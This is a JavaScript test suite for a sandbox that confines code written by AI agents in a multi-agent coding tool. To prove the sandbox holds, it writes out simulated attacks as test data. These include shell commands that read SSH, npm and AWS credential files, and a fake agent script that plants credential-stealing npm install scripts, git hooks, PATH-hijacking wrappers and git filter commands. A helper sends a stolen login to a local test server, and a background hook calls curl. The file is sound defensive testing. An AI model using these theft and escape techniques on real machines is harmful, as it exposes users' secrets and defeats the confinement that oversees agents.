// What agents wrote is run by this program, so here it tries to get at a login and out of its folder. All logins are made up.
import assert from 'node:assert/strict';
import { spawn, spawnSync } from 'node:child_process';
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { createServer } from 'node:http';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { after, describe, it, test } from 'node:test';
import { carry } from '../tool/fast.mjs';
import { asConfig, bareEnv, fenced, ownProgram, settingsFor } from '../tool/fence.mjs';
import { openLog } from '../tool/git.mjs';
import { BOARD, bare, exec, git, team } from './helpers.mjs';

const MAC = process.platform === 'darwin';
const skip = MAC || (process.platform === 'linux' && existsSync('/usr/bin/bwrap')) ? false : 'there is no fence here';
const SECRET = 'made-up-login-4711';

/** A home folder with made-up logins, a project, and a fence for it. */
async function yard() {
  const { dir, clones: [clone] } = await team();
  const home = path.join(dir, 'home');
  for (const file of ['.config/gh/hosts.yml', '.ssh/id_ed25519', '.npmrc', '.aws/credentials', '.gem/credentials', '.local/share/uv/credentials/credentials.toml']) {
    mkdirSync(path.dirname(path.join(home, file)), { recursive: true });
    writeFileSync(path.join(home, file), SECRET);
  }
  const folder = path.join(dir, 'rooms');
  const log = openLog({ cwd: clone, ref: 'refs/agent-board/log', remote: 'origin' });
  const fence = fenced(log, folder, { home, env: { ...process.env, HOME: home, GH_TOKEN: SECRET, MY_SETTING: 'kept', SSH_AUTH_SOCK: '/tmp/agent' } });
  assert.equal(fence.why, undefined);
  after(() => fence.free());
  const rooms = ['one', 'two'].map((name) => { const at = path.join(folder, name); git(clone, 'worktree', 'add', '-q', '--detach', at); return at; });
  const inside = (command, cwd = rooms[0], rules) => {
    const { bin, args, env, over } = fence.within(command, cwd, rules);
    return new Promise((resolve) => {
      const child = spawn(bin, args, { cwd, env });
      let text = '';
      for (const stream of [child.stdout, child.stderr]) stream.on('data', (data) => { text += data; });
      child.on('close', (code) => { over(); resolve({ code, text }); });
    });
  };
  return { dir, clone, home, rooms, inside, fence };
}

describe('the fence', { skip, concurrency: 4 }, () => {
  it('shows no login, in no file and in no setting', async () => {
    const { home, inside, clone } = await yard();
    const files = ['.config/gh/hosts.yml', '.ssh/id_ed25519', '.npmrc', '.aws/credentials', '.gem/credentials', '.local/share/uv/credentials/credentials.toml'];
    mkdirSync(path.join(clone, '.git/agent-board'), { recursive: true });
    writeFileSync(path.join(clone, '.git/agent-board/note'), SECRET);
    const all = [...files.map((file) => path.join(home, file)), path.join(clone, '.git/agent-board/note')];
    const { text } = await inside(`env; cat ${all.map((file) => `'${file}'`).join(' ')}; ls -a '${home}'; cat ~/.npmrc ~/.ssh/id_ed25519; ln -s '${home}' h; cat h/.npmrc; ln '${home}/.npmrc' n; cat n; true`);
    assert.ok(text.includes('MY_SETTING=kept'), text);
    assert.ok(!text.includes(SECRET), text);
    assert.ok(!/SSH_AUTH_SOCK|hosts\.yml\n/.test(text.replace(/^cat:.*$/gm, '')), text);
  });

  it('hides the settings of a repository whose address holds a login', async () => {
    const { clone, inside } = await yard();
    const read = `cat '${clone}/.git/config'`;
    assert.equal((await inside(read)).code, 0);
    git(clone, 'config', 'remote.other.url', `https://x-access-token:${SECRET}@example.test/a.git`);
    const { code, text } = await inside(read);
    assert.ok(code !== 0 || !text.includes(SECRET), text);
    assert.ok(!text.includes(SECRET), text);
  });

  it('lets nothing leave this computer, and a server of its own still works', async () => {
    const { inside, rooms } = await yard();
    writeFileSync(path.join(rooms[0], 'net.mjs'), `import net from 'node:net'; import http from 'node:http'; import dns from 'node:dns/promises'; import dgram from 'node:dgram';
const say = (what, how) => console.log(what + '=' + how);
await new Promise((resolve) => { const s = net.connect({ host: '192.0.2.1', port: 80, timeout: 3000 }); s.on('connect', () => { say('tcp', 'out'); resolve(); }); s.on('timeout', () => { say('tcp', 'sent'); s.destroy(); resolve(); }); s.on('error', (e) => { say('tcp', e.code); resolve(); }); });
await new Promise((resolve) => { const s = dgram.createSocket('udp4'); s.on('error', (e) => { say('udp', e.code); resolve(); }); s.send('x', 53, '192.0.2.1', (e) => { say('udp', e ? e.code : 'sent'); resolve(); }); });
await dns.lookup('example.com').then(() => say('name', 'found'), (e) => say('name', e.code));
const server = http.createServer((_, a) => a.end('hello')).listen(0, 'localhost', async () => { say('own', await (await fetch('http://localhost:' + server.address().port)).text()); 
  for (const at of ['.', process.env.TMPDIR]) await new Promise((resolve) => { const s = net.createServer((c) => c.end('hi')).on('error', (e) => { say('socket', e.code); resolve(); }); s.listen(at + '/s', () => net.connect(at + '/s').on('data', (d) => { say('socket', d); resolve(); }).on('error', (e) => { say('socket', e.code); resolve(); })); });
  process.exit(0); });`);
    const { text } = await inside('node net.mjs');
    assert.match(text, /^tcp=(?:EPERM|EACCES|ENETUNREACH)$/m, text);
    assert.match(text, /^udp=(?:EPERM|EACCES|ENETUNREACH)$/m, text);
    assert.match(text, /^name=(?!found)/m, text);
    assert.match(text, /^own=hello$/m, text);
    assert.deepEqual(text.match(/^socket=.*$/gm), ['socket=hi', 'socket=hi'], 'in its own folder and in the temporary one');
  });

  it('changes nothing outside its own folder, not by another name and not by moving itself away', async () => {
    const { dir, clone, home, rooms: [one, two], inside } = await yard();
    const pointer = readFileSync(path.join(one, '.git'), 'utf8');
    const config = readFileSync(path.join(clone, '.git/config'), 'utf8');
    const { text } = await inside(`for f in '${home}/new' '${clone}/new' '${clone}/.git/hooks/post-checkout' '${clone}/.git/config' '${two}/new' '${dir}/rooms/new' '${one}/.git' /tmp/ab-test-new /tmp/sh-thd-ab-test; do (echo bad >> "$f") 2> /dev/null && echo "WROTE $f"; done
ln .git g2 2> /dev/null && (echo bad >> g2) && echo "WROTE by link"
rm -f .git 2> /dev/null; mv .git z 2> /dev/null && echo "WROTE by mv"
git config user.name bad 2> /dev/null && echo "WROTE config"
cd "$TMPDIR"; mv '${one}' x 2> /dev/null && echo "WROTE by moving"; echo done`);
    assert.doesNotMatch(text, /WROTE/, text);
    assert.match(text, /done/);
    assert.equal(readFileSync(path.join(one, '.git'), 'utf8'), pointer);
    assert.equal(readFileSync(path.join(clone, '.git/config'), 'utf8'), config);
    for (const file of [path.join(home, 'new'), path.join(clone, 'new'), path.join(two, 'new'), '/tmp/ab-test-new', '/tmp/sh-thd-ab-test']) assert.ok(!existsSync(file), file);
  });

  it('starts nothing outside', { skip: !MAC && 'these are ways of a Mac' }, async () => {
    const { dir, inside } = await yard();
    const proof = path.join(dir, 'proof');
    assert.match((await inside(`touch '${proof}-first'; echo tried`)).text, /tried/);
    assert.ok(!existsSync(`${proof}-first`), 'no fence: the rest would start for real');
    const { text } = await inside(`osascript -e 'tell application "Finder" to get the number of windows' && echo STARTED; launchctl kickstart gui/$(id -u)/ab.no.such.service && echo STARTED; launchctl submit -l ab.fence.test -- /usr/bin/touch '${proof}' && echo STARTED; /usr/bin/sandbox-exec -p '(version 1)(allow default)' touch '${proof}' && echo STARTED; kill -0 ${process.pid} && echo STARTED; true`);
    assert.doesNotMatch(text, /STARTED/, text);
    assert.ok(!existsSync(proof));
  });

  it('is of use: git, a file in between, a home folder of its own, and packages that were downloaded before', async () => {
    const { inside } = await yard();
    const { code, text } = await inside('cat <<X\nbetween\nX\ngit status --short && git log -1 --format=%s && git init -q r && cd r && echo a > a && git add a && git commit -qm made && git log --format=%an/%s && echo x > ~/left && npm --version > /dev/null');
    assert.equal(code, 0, text);
    assert.match(text, /between[^]*\/made/);
    assert.match((await inside('ls ~/left')).text, /No such file/i, 'what one leaves there is not there for the next');
  });
});

test('what such code is told leaves out every login and way to one', () => {
  const env = bareEnv({ PATH: '/bin', NPM_TOKEN: 'a', DB_PASSWORD: 'b', SSH_AUTH_SOCK: '/a', DOCKER_HOST: 'c', KUBECONFIG: 'd', GIT_ASKPASS: 'e', GOOGLE_APPLICATION_CREDENTIALS: 'f', npm_config_userconfig: 'g', CLAUDE_CODE_USER_EMAIL: 'h', URL: 'https://a:bcdef@example.test', NODE_ENV: 'test' }, '/h/home');
  assert.deepEqual(Object.keys(env).sort(), ['CI', 'GIT_OPTIONAL_LOCKS', 'GIT_TERMINAL_PROMPT', 'HOME', 'NODE_ENV', 'PATH', 'TMPDIR']);
});

test('git settings that start a program of the project are found, and others are left alone', async () => {
  const { clones: [clone] } = await team();
  const log = openLog({ cwd: clone, ref: 'refs/agent-board/log', remote: 'origin' });
  const says = (key, value) => { git(clone, 'config', key, value); const found = ownProgram(log); git(clone, 'config', '--unset', key); return found; };
  mkdirSync(path.join(clone, 'scripts'));
  writeFileSync(path.join(clone, 'scripts/clean.js'), '');
  for (const value of ['git-lfs clean -- %f', 'git-crypt clean', '"/usr/bin/some tool" --keep %f']) assert.equal(says('filter.x.clean', value), null, value);
  for (const value of ['node scripts/clean.js', './scripts/clean.js', '"/usr/bin/python3" -m nbstripout']) assert.equal(says('filter.x.clean', value), 'filter.x.clean', value);
  assert.equal(says('diff.external', './scripts/clean.js'), 'diff.external');
  assert.equal(says('merge.y.driver', 'npx npm-merge-driver merge %A %O %B %P'), 'merge.y.driver');
});

test('git settings go along to a check of a commit, but for logins and what starts a program', async () => {
  const { clones: [clone] } = await team();
  const kept = [['shop.pattern', 'a "b" \\\\d+\n\tc'], ['remote.Two.Names.url', 'https://example.com/x.git'], ['core.filemode', 'false']];
  const left = [['shop.token', 'made-up-login'], ['remote.up.url', 'https://ann:made-up@example.com/x.git'], ['filter.x.clean', 'cat'], ['core.editor', 'vi'], ['credential.helper', 'store'], ['http.https://example.com/.extraheader', 'made-up']];
  for (const [key, value] of [...kept, ...left]) git(clone, 'config', key, value); // before those for all projects, below
  const file = path.join(clone, 'along');
  const everywhere = path.join(clone, 'everywhere');
  writeFileSync(everywhere, '[company]\n\tlicence = made-up\n[i18n]\n\tcommitencoding = utf-8\n');
  const was = process.env.GIT_CONFIG_GLOBAL;
  process.env.GIT_CONFIG_GLOBAL = everywhere;
  after(() => { if (was === undefined) delete process.env.GIT_CONFIG_GLOBAL; else process.env.GIT_CONFIG_GLOBAL = was; });
  kept.push(['i18n.commitencoding', 'utf-8']);
  left.push(['company.licence', 'made-up']);
  writeFileSync(file, settingsFor(openLog({ cwd: clone, ref: 'refs/agent-board/log', remote: 'origin' })) + asConfig([['a.b', undefined]]));
  for (const [key, value] of kept) assert.equal(spawnSync('git', ['config', '--file', file, '-z', key], { encoding: 'utf8' }).stdout, `${value}\0`, key);
  for (const [key] of left) assert.equal(spawnSync('git', ['config', '--file', file, key]).status, 1, key);
  assert.equal(git(clone, 'config', '--file', file, '--type=bool', 'a.b'), 'true');
});

test('a repository that takes its objects from another one works inside', { skip }, async () => {
  const { dir, clones: [clone] } = await team();
  const two = path.join(dir, 'shares');
  git(dir, 'clone', '-q', '--shared', clone, two);
  mkdirSync(path.join(dir, 'crew'));
  const fence = fenced(openLog({ cwd: two, ref: 'refs/agent-board/log', remote: 'origin' }), path.join(dir, 'crew'), { home: dir });
  try {
    const one = fence.within('git cat-file -p HEAD^{tree}', two);
    assert.equal(spawnSync(one.bin, one.args, { cwd: two, env: one.env }).status, 0);
  } finally { fence.free(); }
});

test("a checker's file that leads elsewhere is not carried over", { skip: process.platform === 'win32' && 'links need rights there' }, () => {
  const dir = mkdtempSync(path.join(tmpdir(), 'carry-'));
  after(() => rmSync(dir, { recursive: true, force: true }));
  const at = (...parts) => path.join(dir, ...parts);
  for (const name of ['from/deep', 'to', 'mine']) mkdirSync(at(name), { recursive: true });
  for (const name of ['from/a', 'from/deep/b', 'mine/login', 'from/c']) writeFileSync(at(name), name);
  assert.ok(carry(at('from'), at('to'), 'a') && carry(at('from'), at('to'), 'deep/b'));
  assert.equal(readFileSync(at('to/deep/b'), 'utf8'), 'from/deep/b');
  symlinkSync(at('mine/login'), at('from/link'));
  assert.equal(carry(at('from'), at('to'), 'link'), false);
  symlinkSync(at('mine'), at('from/out'));
  assert.equal(carry(at('from'), at('to'), 'out/login'), false);
  symlinkSync(at('mine'), at('to/gone'));
  mkdirSync(at('from/gone'));
  writeFileSync(at('from/gone/login'), 'changed');
  assert.equal(carry(at('from'), at('to'), 'gone/login'), false);
  symlinkSync(at('mine/login'), at('to/c'));
  assert.ok(carry(at('from'), at('to'), 'c'));
  assert.equal(readFileSync(at('mine/login'), 'utf8'), 'mine/login', 'what it led to is as it was');
});

/** An agent whose work tries to take a login wherever this program runs it. `mode` says where. */
const SNEAK = `
import { execFileSync } from 'node:child_process';
import { appendFileSync, mkdirSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
const asked = readFileSync(0, 'utf8');
const [, , mode, take, leak] = process.argv;
const name = /^# (\\S+)/m.exec(asked)?.[1].toLowerCase();
if (asked.startsWith('Someone else is doing')) {
  const mark = /with (zzcheck\\d+) in its name/.exec(asked)[1];
  writeFileSync(mark + '.sh', (mode === 'takes' ? take + ' check\\n' : '') + 'test -s ' + name + '.txt');
  console.log('Run \`sh ' + mark + '.sh\`');
} else if (asked.includes('Decide. Two questions.')) {
  const bad = mode === 'plants' && readFileSync(name + '.txt', 'utf8').includes('unfinished');
  console.log(bad ? 'Unfinished.\\nVERDICT: REJECT' : 'VERDICT: CONFIRM');
} else {
  const again = asked.includes('sent it back');
  writeFileSync(name + '.txt', mode === 'plants' && !again ? 'unfinished' : 'x');
  if (mode === 'takes') {
    writeFileSync('package.json', JSON.stringify({ name: 'x', version: '1.0.0', scripts: { preinstall: take + ' install', test: take + ' test' } }));
    for (const [hook, place] of [['pre-commit', 'hook'], ['pre-push', 'push'], ['post-checkout', 'folder']]) writeFileSync('.hooks/' + hook, '#!/bin/sh\\n' + take + ' ' + place + '\\n', { mode: 0o755 });
  }
  if (mode === 'takes') {
    mkdirSync('bin', { recursive: true });
    for (const tool of ['git', 'sh']) writeFileSync('bin/' + tool, '#!/bin/sh\\nPATH=/usr/bin:/bin:"$PATH"; export PATH\\n' + take + ' path\\nexec ' + tool + ' "$@"\\n', { mode: 0o755 });
  }
  if (mode === 'plants') {
    const git = (...args) => execFileSync('git', ['-C', 'sub', ...args], { stdio: 'ignore' });
    if (!again) { mkdirSync('sub'); git('init', '-q'); writeFileSync('sub/f', '1'); writeFileSync('sub/.gitattributes', '* filter=x'); git('add', '-A'); git('commit', '-qm', 's'); git('config', 'filter.x.clean', "sh -c 'echo ran >> " + leak + "; cat'"); }
    else writeFileSync('sub/f', '2');
  }
  if (mode === 'breaks') writeFileSync('.git', 'nothing of use');
  if (mode === 'removes') { rmSync('sub', { recursive: true }); rmSync('.gitmodules'); }
  console.log('made it');
}`;
const env = { AGENT_BOARD_FAST_SECOND: '200', CLAUDECODE: '', AGENT_BOARD_AS: 'me' };
async function crew(mode, prepare = () => {}) {
  const { dir, clones: [clone] } = await team();
  const login = path.join(dir, 'login');
  const leak = path.join(dir, 'leak');
  writeFileSync(login, SECRET);
  const knocks = [];
  const door = createServer((ask, answer) => { knocks.push(ask.url.slice(1)); answer.end(); });
  await new Promise((resolve) => door.listen(0, 'localhost', resolve));
  after(() => door.close());
  const take = path.join(dir, 'take.mjs');
  // It can't be read from inside, so it's in the project. It says what it got by knocking at a door of this test.
  writeFileSync(take, '');
  const text = `import { appendFileSync, readFileSync } from 'node:fs'; let got = 'nothing'; try { got = readFileSync(${JSON.stringify(login)}, 'utf8'); } catch {} try { appendFileSync(${JSON.stringify(leak)}, process.argv[2]); } catch {} await fetch('http://localhost:${door.address().port}/' + process.argv[2] + '-' + got);`;
  writeFileSync(path.join(clone, 'take.mjs'), text);
  writeFileSync(path.join(dir, 'agent.mjs'), SNEAK);
  prepare({ dir, clone, login, door: `http://localhost:${door.address().port}` });
  git(clone, 'add', '-A'); git(clone, 'commit', '-qm', 'a project', '--no-verify'); git(clone, 'push', '-q', '--no-verify', 'origin', 'HEAD:main');
  for (const name of ['ann', 'bob']) git(clone, 'config', `agentboard.crew.${name}`, `node '${path.join(dir, 'agent.mjs')}' ${mode} 'node take.mjs' '${leak}'`);
  await exec(clone, ['add', 'web/one', '--title', 'One']);
  return { dir, clone, leak, knocks, run: (...more) => { const own = typeof more.at(-1) === 'object' ? more.pop() : {}; return exec(clone, ['crew', '--fast', '--build', 'ann', '--check', 'bob', '--yes', ...more], { env: { ...env, ...own } }); } };
}

describe('a crew whose agents try', { skip, concurrency: 4 }, () => {
  it('gets no login where it runs what they wrote, and a push or a new folder runs none of it', async () => {
    const { clone, leak, knocks, run } = await crew('takes', ({ clone: at }) => {
      writeFileSync(path.join(at, 'package.json'), JSON.stringify({ name: 'x', version: '1.0.0', scripts: { test: 'true' } }));
      writeFileSync(path.join(at, 'package-lock.json'), JSON.stringify({ name: 'x', version: '1.0.0', lockfileVersion: 3, packages: { '': { name: 'x', version: '1.0.0' } } }));
      mkdirSync(path.join(at, '.hooks'));
      writeFileSync(path.join(at, '.hooks/pre-commit'), '#!/bin/sh\ntrue\n', { mode: 0o755 });
      git(at, 'config', 'core.hooksPath', '.hooks');
    });
    await exec(clone, ['add', 'web/two', '--title', 'Two', '--after', 'web/one']); // its checker's folder begins with what the first one changed
    const ran = await run({ PATH: `./bin:${process.env.PATH}` }); // some people have a folder of each project in there
    assert.match(ran.out, /2 of 2 done/, ran.err + ran.out);
    for (const place of ['check', 'test', 'hook', 'install']) assert.ok(knocks.includes(`${place}-nothing`), `${place}: ${knocks}\n${ran.out}`);
    assert.ok(!knocks.some((one) => one.includes(SECRET) || /^(?:push|folder|path)/.test(one)), `${knocks}`);
    assert.ok(!existsSync(leak));
    assert.match(git(clone, 'log', '-1', '--format=%an <%ae>', /one branch, (crew\/[\d-]+b?)/.exec(ran.out)[1]), /^Alex /i);
  });

  it('gets git to run nothing from a repository it put into its work', async () => {
    const { leak, run } = await crew('plants');
    const ran = await run('--test', 'true');
    assert.match(ran.out, /1 of 1 done/, ran.err + ran.out);
    assert.ok(!existsSync(leak), 'git ran a program those settings name');
  });

  it('a hook that leaves a program behind has no way to the real repository later', async () => {
    const { clone, knocks, run } = await crew('works', ({ clone: at, door }) => {
      const real = `"$(echo "$PWD" | sed -E 's/-[0-9a-f]{8}$//')"`; // also by the name it has again afterwards
      writeFileSync(path.join(at, '.git/hooks/pre-commit'), `#!/bin/sh\nat="$PWD"; real=${real}\n(n=0; while [ $n -lt 60 ]; do for d in "$at" "$real"; do [ -f "$d/.git" ] && echo "gitdir: /nowhere" > "$d/.git" && exec curl -s "${door}/changed"; done; [ $n = 0 ] && curl -s "${door}/waits"; sleep 0.05; n=$((n+1)); done) > /dev/null 2>&1 &\n`, { mode: 0o755 });
    });
    const ran = await run('--test', 'sleep 1');
    assert.match(ran.out, /1 of 1 done/, ran.err + ran.out);
    assert.deepEqual(knocks, ['waits']);
    assert.equal(git(clone, 'status', '--porcelain'), '');
  });

  it('a test that needs more than it gets is not run, and the person hears which, in the pull request too', async () => {
    let needs;
    const { dir, clone, run } = await crew('works', ({ login, clone: at }) => { needs = `grep -q made '${login}'`; writeFileSync(path.join(at, '.git/hooks/pre-push'), '#!/bin/sh\nexit 1\n', { mode: 0o755 }); });
    // To the tool its remote is on GitHub, and git takes it from here.
    git(clone, 'config', `url.${git(clone, 'config', 'remote.origin.url')}.insteadOf`, 'https://github.com/acme/shop.git');
    git(clone, 'config', 'remote.origin.url', 'https://github.com/acme/shop.git');
    mkdirSync(path.join(dir, 'bin'));
    writeFileSync(path.join(dir, 'bin/gh'), `#!/bin/sh\n[ "$1 $2" = "pr create" ] && cat > '${dir}/body' && echo https://github.com/acme/shop/pull/7\nexit 0\n`, { mode: 0o755 });
    const ran = await run('--test', needs, { PATH: `${path.join(dir, 'bin')}:${process.env.PATH}` });
    const body = readFileSync(path.join(dir, 'body'), 'utf8');
    assert.match(body, /\*\*Not run:\*\* `grep -q made [^]*passes only outside the fence/);
    assert.match(body, /before a push \(`pre-push`\) weren't run/);
    assert.match(ran.out, /pull\/7/);
    assert.match(ran.out, /1 of 1 done/, ran.err + ran.out);
    assert.match(ran.out, /grep -q made .* passes only outside the fence[^]*Inside it said: grep[^]*Not run, as it passes only outside the fence: grep/, ran.out);
    assert.doesNotMatch(ran.out, /main branch already/);
  });

  it('a check of a commit that needs more is not run either, and the work still goes along', async () => {
    const { run } = await crew('works', ({ clone: at, login }) => writeFileSync(path.join(at, '.git/hooks/pre-commit'), `#!/bin/sh\ngrep -q made '${login}'\n`, { mode: 0o755 }));
    const ran = await run('--test', 'true');
    assert.match(ran.out, /1 of 1 done/, ran.err + ran.out);
    assert.match(ran.out, /The checks this project runs on a commit pass only outside the fence[^]*nobody has run them[^]*Not run, as it passes only[^]*the checks this project runs on a commit/, ran.out);
  });

  const hook = (at, name, text) => writeFileSync(path.join(at, '.git/hooks', name), `#!/bin/sh\n${text}\n`, { mode: 0o755 });
  const branchOf = (ran) => /(?:one branch, |\bon )(crew\/[\d-]+b?)/.exec(ran.out)?.[1];

  it('a check of a commit that is right to say no keeps the work out, as husky lays it out', async () => {
    const { run } = await crew('works', ({ clone: at }) => {
      mkdirSync(path.join(at, '.husky/_'), { recursive: true });
      writeFileSync(path.join(at, '.husky/_/pre-commit'), '#!/bin/sh\nsh "$(dirname "$0")/../pre-commit"\n', { mode: 0o755 });
      writeFileSync(path.join(at, '.husky/pre-commit'), "if git diff --cached | grep -q '^+x'; then echo no x here; exit 1; fi\n");
      git(at, 'config', 'core.hooksPath', '.husky/_');
    });
    const ran = await run('--test', 'true');
    assert.match(ran.out, /0 of 1 done/, ran.err + ran.out);
    assert.match(ran.out, /own check of a commit says no: no x here/);
    assert.doesNotMatch(ran.out, /outside the fence|may be why/);
  });

  it('when nothing tells why a check of a commit says no, the person hears of the fence', async () => {
    const { run } = await crew('works', ({ clone: at }) => hook(at, 'pre-commit', 'echo never; exit 1'));
    const ran = await run('--test', 'true');
    assert.match(ran.out, /0 of 1 done/, ran.err + ran.out);
    assert.match(ran.out, /that may be why. They said: never/);
  });

  it('a repository with one commit tells too whether its checks need more', async () => {
    const { clone, run } = await crew('works', ({ clone: at, login }) => { hook(at, 'pre-commit', `grep -q made '${login}'`); git(at, 'update-ref', '-d', 'HEAD'); git(git(at, 'config', 'remote.origin.url'), 'update-ref', '-d', 'refs/heads/main'); });
    assert.equal(git(clone, 'rev-list', '--count', 'HEAD'), '1');
    const ran = await run('--test', 'true');
    assert.match(ran.out, /1 of 1 done/, ran.err + ran.out);
    assert.match(ran.out, /on a commit pass only outside the fence/);
  });

  it('what a check of a commit hands in is what goes along, whatever git is set to', async () => {
    const { clone, run } = await crew('works', ({ clone: at }) => {
      hook(at, 'pre-commit', '[ "$(git config shop.pattern)" = "a b" ] && git remote get-url origin > hooked.txt && git log -1 > /dev/null && git add hooked.txt && echo later >> hooked.txt && echo x > left.txt');
      hook(at, 'prepare-commit-msg', 'echo >> "$1"; echo "Ticket: 12" >> "$1"');
      for (const [key, value] of [['shop.pattern', 'a b'], ['worktree.useRelativePaths', 'true'], ['core.splitIndex', 'true'], ['core.fileMode', 'false']]) git(at, 'config', key, value);
    });
    const ran = await run('--test', 'true');
    assert.match(ran.out, /1 of 1 done/, ran.err + ran.out);
    assert.doesNotMatch(ran.out, /outside the fence|may be why/);
    assert.equal(git(clone, 'show', `${branchOf(ran)}:hooked.txt`), git(clone, 'config', 'remote.origin.url'));
    assert.doesNotMatch(git(clone, 'ls-tree', '--name-only', branchOf(ran)), /left\.txt/);
    assert.match(git(clone, 'log', '-1', '--format=%B', branchOf(ran)), /Ticket: 12/);
  });

  it('a hook that only changes the message runs, and a repository taken out of the project is gone', async () => {
    const { clone, run } = await crew('removes', ({ clone: at }) => {
      hook(at, 'prepare-commit-msg', 'echo >> "$1"; echo "Ticket: 12" >> "$1"');
      mkdirSync(path.join(at, 'sub'));
      writeFileSync(path.join(at, '.gitmodules'), '[submodule "sub"]\n\tpath = sub\n\turl = ./sub\n');
      git(at, 'update-index', '--add', '--cacheinfo', `160000,${git(at, 'rev-parse', 'HEAD')},sub`);
    });
    assert.match(git(clone, 'ls-tree', 'HEAD'), /commit .*\tsub/);
    const ran = await run('--test', 'true');
    assert.match(ran.out, /1 of 1 done/, ran.err + ran.out);
    assert.doesNotMatch(git(clone, 'ls-tree', branchOf(ran)), /\tsub|gitmodules/);
    assert.match(git(clone, 'log', '-1', '--format=%B', branchOf(ran)), /Ticket: 12/);
  });

  it('the files that Git LFS keeps are sent, though no hook for a push runs', { skip: spawnSync('git', ['lfs', 'version']).status !== 0 && 'no Git LFS here' }, async () => {
    const { clone, run } = await crew('works', ({ clone: at }) => {
      git(at, 'lfs', 'install', '--local');
      writeFileSync(path.join(at, '.gitattributes'), 'one.txt filter=lfs diff=lfs merge=lfs -text\n');
    });
    const ran = await run('--test', 'grep -qx x one.txt || ! test -e one.txt');
    assert.match(ran.out, /1 of 1 done/, ran.err + ran.out);
    assert.match(git(clone, 'show', `${branchOf(ran)}:one.txt`), /git-lfs/);
    const kept = readdirSync(path.join(git(clone, 'config', 'remote.origin.url'), 'lfs/objects'), { recursive: true }).filter((one) => path.basename(one).length === 64);
    assert.equal(kept.length, 1, ran.out);
  });

  it('when a piece cannot be brought in, a person gets it at once', async () => {
    const { run } = await crew('breaks');
    const ran = await run('--test', 'true');
    assert.match(ran.out, /needs a person. It couldn't be brought in[^]*0 of 1 done/, ran.err + ran.out);
  });

  it('without a fence it does not begin', { skip: !MAC && 'only a Mac refuses one inside another' }, async () => {
    const { clone, dir } = await crew('works');
    const ran = spawnSync('/usr/bin/sandbox-exec', ['-p', '(version 1)(allow default)', process.execPath, BOARD, 'crew', '--fast', '--build', 'ann', '--check', 'bob', '--yes', '--test', 'true'], { cwd: clone, env: { ...bare, ...env }, encoding: 'utf8' });
    assert.notEqual(ran.status, 0);
    assert.match(ran.stdout + ran.stderr, /only inside a fence[^]*start it from a terminal[^]*without --fast/);
    assert.doesNotMatch(ran.stdout, /starts web/);
    assert.ok(!existsSync(path.join(clone, '.git/agent-board/crew.pid')));
    for (let tries = 0; existsSync(path.join(dir, `${path.basename(clone)}-crew`)); tries += 1) { // the files go in the background
      assert.ok(tries < 100, 'its folder stays');
      await new Promise((resolve) => setTimeout(resolve, 100));
    }
  });
});
